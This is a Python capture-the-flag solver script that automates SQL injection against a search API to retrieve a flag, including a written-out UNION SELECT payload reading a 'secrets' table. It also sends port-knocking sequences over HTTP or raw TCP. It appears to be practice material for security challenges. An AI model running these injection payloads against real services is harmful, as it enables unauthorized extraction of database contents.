#!/usr/bin/env python3
"""
solve_web.py -- web-challenge helpers: SQL injection search and port knocking.

SQL injection (retrieve a flag from a search API):
    python3 solve_web.py sqli --url http://host:50010/search --q Widget
    python3 solve_web.py sqli --url http://host:50010/search \
        --payload "' UNION SELECT id, flag FROM secrets-- "

Port knocking (doorman):
    python3 solve_web.py knock --base http://host --ports 9001,9002,9003
    python3 solve_web.py knock --base http://host --ports 9001,9002,9003 \
        --knock-path /knock/{p} --flag-path /flag
    python3 solve_web.py knock --tcp host --ports 9001,9002,9003   # raw SYN knock
"""
import sys, os, argparse
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import weblib as W


def do_sqli(a):
    payloads = [a.payload] if a.payload else None
    results = W.sqli_search(a.url, q=a.q, payloads=payloads, param=a.param)
    found = None
    for p, body in results:
        flag = W.find_flag(body)
        print("[*] payload: %s" % p)
        print("    %s" % (body[:300].replace("\n", " ")))
        if flag and not found:
            found = flag
    if found:
        print("\n[+] FLAG: %s" % found)
        return 0
    print("\n[-] no flag found; try --payload with the leaky column/table names above")
    return 1


def do_knock(a):
    ports = [int(p) for p in a.ports.split(",")]
    if a.tcp:
        W.port_knock_tcp(a.tcp, ports)
        print("[+] sequence sent (raw TCP); open the flag endpoint yourself")
        return 0
    status, body = W.port_knock_http(a.base, ports, path_template=a.knock_path,
                                     flag_path=a.flag_path)
    print("[*] flag endpoint status %s" % status)
    print(body)
    flag = W.find_flag(body)
    print("\n[+] FLAG: %s" % flag if flag else "\n[-] no flag in the response")
    return 0 if flag else 1


def main():
    ap = argparse.ArgumentParser(description="web challenge helpers")
    sub = ap.add_subparsers(dest="cmd", required=True)
    s = sub.add_parser("sqli"); s.add_argument("--url", required=True)
    s.add_argument("--q", default="Widget"); s.add_argument("--param", default="q")
    s.add_argument("--payload", default=None)
    k = sub.add_parser("knock"); k.add_argument("--base", default="http://host")
    k.add_argument("--tcp", default=None, help="host for a raw TCP knock")
    k.add_argument("--ports", required=True)
    k.add_argument("--knock-path", default="/knock/{p}")
    k.add_argument("--flag-path", default="/flag")
    args = ap.parse_args()
    return do_sqli(args) if args.cmd == "sqli" else do_knock(args)


if __name__ == "__main__":
    sys.exit(main())
